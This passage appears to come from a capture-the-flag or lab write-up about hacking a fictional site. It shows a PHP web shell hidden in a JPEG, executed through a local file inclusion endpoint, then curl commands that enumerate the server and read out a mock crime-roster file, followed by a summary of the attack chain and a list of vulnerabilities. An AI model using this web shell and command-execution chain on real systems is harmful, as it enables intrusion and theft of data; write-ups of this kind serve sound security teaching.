[winternight@WinterNight01 ~]$ curl -s "https://hailmary.info/hmvault/uploads/73e97394b7b1f503.jpeg?cmd=whoami" | strings | tail -5
...
<?php system($_GET["cmd"]); ?>
```

Accessing the file directly (not through `/backends`) returns the raw PHP without executing it — the file must be **included** via the LFI to get execution. This confirms the `/backends?page=` endpoint is the execution vector.

---

### Clean RCE Output with Base64 Encoding

The JPEG binary data mixed with command output makes parsing messy. Pipe command output through `base64` so we get a clean string to extract:

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/backends" \
  --data-urlencode "page=/hmvault/uploads/73e97394b7b1f503.jpeg" \
  --data-urlencode "cmd= whoami | base64" \
  -b admin_cookies.txt \
  | strings \
  | grep -E "^[A-Za-z0-9+/]+=*$"
...
d3d3LWRhdGEK
[winternight@WinterNight01 ~]$ echo 'd3d3LWRhdGEK' | base64 -d
www-data
```

The `grep -E "^[A-Za-z0-9+/]+=*$"` regex matches valid base64 strings (alphanumeric + `+` `/`, optionally ending in `=` padding). Everything else from the JPEG binary is filtered out. Then `base64 -d` decodes the result.

---

### Enumerate the Filesystem

**List the root directory:**

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/backends" \
  --data-urlencode "page=/hmvault/uploads/73e97394b7b1f503.jpeg" \
  --data-urlencode "cmd=ls / | base64" \
  -b admin_cookies.txt | strings | grep -E "^[A-Za-z0-9+/]+=*$" | tail -5
...
YmluCmJpbi51c3ItaXMtbWVyZ2VkCmJvb3QKZGV2CmV0Ywpob21lCmxpYgpsaWIudXNyLWlzLW1l
cmdlZApsaWI2NApsb3N0K2ZvdW5kCm1lZGlhCm1udApvcHQKcHJvYwpyb290CnJ1bgpzYmluCnNi
aW4udXNyLWlzLW1lcmdlZApzbmFwCnNydgpzeXMKdG1wCnVzcgp2YXIK
[winternight@WinterNight01 ~]$ echo 'YmluCmJpbi51c3ItaXMtbWVyZ2VkCmJvb3QKZGV2CmV0Ywpob21lCmxpYgpsaWIudXNyLWlzLW1l
cmdlZApsaWI2NApsb3N0K2ZvdW5kCm1lZGlhCm1udApvcHQKcHJvYwpyb290CnJ1bgpzYmluCnNi
aW4udXNyLWlzLW1lcmdlZApzbmFwCnNydgpzeXMKdG1wCnVzcgp2YXIK' | base64 -d
bin
bin.usr-is-merged
boot
dev
etc
home
lib
lib.usr-is-merged
lib64
lost+found
media
mnt
opt
proc
root
run
sbin
sbin.usr-is-merged
snap
srv
sys
tmp
usr
var
```

Standard Ubuntu root filesystem confirmed. `| tail -5` is used here because the long base64 output spans multiple lines — we grab the last chunk which contains the actual content.

**Locate the hmvault directory:**

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/backends" \
  --data-urlencode "page=/hmvault/uploads/73e97394b7b1f503.jpeg" \
  --data-urlencode "cmd=find / -name 'hmvault' -type d 2>/dev/null | base64" \
  -b admin_cookies.txt | strings | grep -E "^[A-Za-z0-9+/]+=*$" | tail -5
...
L3Zhci93d3cvaHRtbC9obXZhdWx0Cg==
[winternight@WinterNight01 ~]$ echo 'L3Zhci93d3cvaHRtbC9obXZhdWx0Cg==' | base64 -d
/var/www/html/hmvault
```

`find / -name 'hmvault' -type d` searches the whole filesystem for a directory named `hmvault`. `2>/dev/null` discards permission-denied errors so the output is clean. Path confirmed: `/var/www/html/hmvault`.

**List contents of hmvault:**

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/backends" \
  --data-urlencode "page=/hmvault/uploads/73e97394b7b1f503.jpeg" \
  --data-urlencode "cmd=ls /var/www/html/hmvault | base64" \
  -b admin_cookies.txt | strings | grep -E "^[A-Za-z0-9+/]+=*$" | awk 'length > 20'
aGFpbG1hcnlfdXNlcnNsaXN0LnR4dAp1cGxvYWRfaGFpbG1hcnkucGhwCnVwbG9hZHMK
[winternight@WinterNight01 ~]$ echo 'aGFpbG1hcnlfdXNlcnNsaXN0LnR4dAp1cGxvYWRfaGFpbG1hcnkucGhwCnVwbG9hZHMK' | base64 -d
hailmary_userslist.txt
upload_hailmary.php
uploads
```

`awk 'length > 20'` filters out short strings (JPEG noise tends to produce short base64-like chunks). Three items found: the upload script, the uploads directory, and **`hailmary_userslist.txt`** — the target file.

---

### Read the Target File

```
[winternight@WinterNight01 ~]$ curl -s -G "https://hailmary.info/backends" \
  --data-urlencode "page=/hmvault/uploads/73e97394b7b1f503.jpeg" \
  --data-urlencode "cmd=cat /var/www/html/hmvault/hailmary_userslist.txt | base64" \
  -b admin_cookies.txt | strings | grep -E "^[A-Za-z0-9+/]+=*$" | awk 'length > 20'
WzAxXSBTYWx2YXRvcmUgUm9tYW5vCkFsaWFzIDogSWwgQ2FwbwpSb2xl...
[winternight@WinterNight01 ~]$ echo 'WzAxXSBTYWx2YXRvcmUg...' | base64 -d
[01] Salvatore Romano
Alias : Il Capo
Role : Crime Boss
Ops : Extortion / Illegal Casinos
Status : ACTIVE

[02] Marco Bellini
Alias : The Accountant
Role : Financial Handler
Ops : Money Laundering / Offshore Accounts
Status : UNDER INVESTIGATION

[03] Luca Moretti
Alias : The Blade
Role : Enforcer
Ops : Debt Collection / Eliminations
Status : AT LARGE

[04] Giovanni Russo
Alias : Old Wolf
Role : Consigliere
Ops : Strategy / Negotiations
Status : ACTIVE

[05] Antonio DeLuca
Alias : The Smuggler
Role : Logistics
Ops : Drug & Weapons Transport
Status : WANTED

[06] Carlo Vitale
Alias : The Banker
Role : Financier
Ops : Shell Companies / Illegal Investment
Status : UNDER SURVEILLANCE

[07] Enzo Ricci
Alias : The Driver
Role : Transport Specialist
Ops : Getaway Routes / Vehicles
Status : ACTIVE

[08] Vittorio Mancini
Alias : The Judge
Role : Internal Affairs
Ops : Discipline / Internal Justice
Status : UNKNOWN

[09] Franco Lombardi
Alias : The Butcher
Role : Hitman
Ops : Contract Killings
Status : AT LARGE

[10] Alessio Conti
Alias : The Ghost
Role : Intelligence
Ops : Surveillance / Informants
Status : CLASSIFIED
```

File exfiltrated. Mission complete.

---

## Summary

| Step | Technique | Detail |
|---|---|---|
| 1 | Web fingerprinting | HTML comment leaked developer handle `luna.cyph3r` |
| 2 | Directory fuzzing | ffuf found `api/`, `reset`, `verify`, `swagger.json` |
| 3 | Source analysis | `app.js` revealed full reset flow and admin panel route |
| 4 | IDOR | `/api/auth/users/{id}` unauthenticated — dumped both user accounts |
| 5 | OSINT | Instagram revealed DOB and 4-digit code for `casielllis` |
| 6 | Password reset abuse | Reset API returned plaintext password with no email step |
| 7 | SQL injection | UNION-based SQLi in `get_chart?q=` dumped admin password |
| 8 | Admin login | Used dumped password to authenticate as admin |
| 9 | Polyglot upload | JPEG + PHP web shell bypassed file type check |
| 10 | LFI → RCE | `/backends?page=` included the uploaded file, executing the shell |
| 11 | RCE + base64 | Commands piped through `base64` to cleanly extract output from binary |

### Vulnerabilities

- **HTML comment disclosure** — Developer username exposed in page source
- **IDOR** — `/api/auth/users/{id}` unauthenticated, exposes full user objects
- **Insecure password reset** — DOB + 4-digit code as the only factors; password returned in API response
- **Plaintext password storage** — No hashing in the database
- **SQL Injection** — Unsanitized `q=` parameter in `get_chart` endpoint
- **Client-side admin check** — `is_admin` stored in localStorage, not enforced server-side for the menu
- **Unrestricted file upload** — MIME/magic byte check bypassable with a polyglot file
- **Local File Inclusion (LFI)** — `/backends?page=` includes arbitrary files, enabling RCE when upload is chained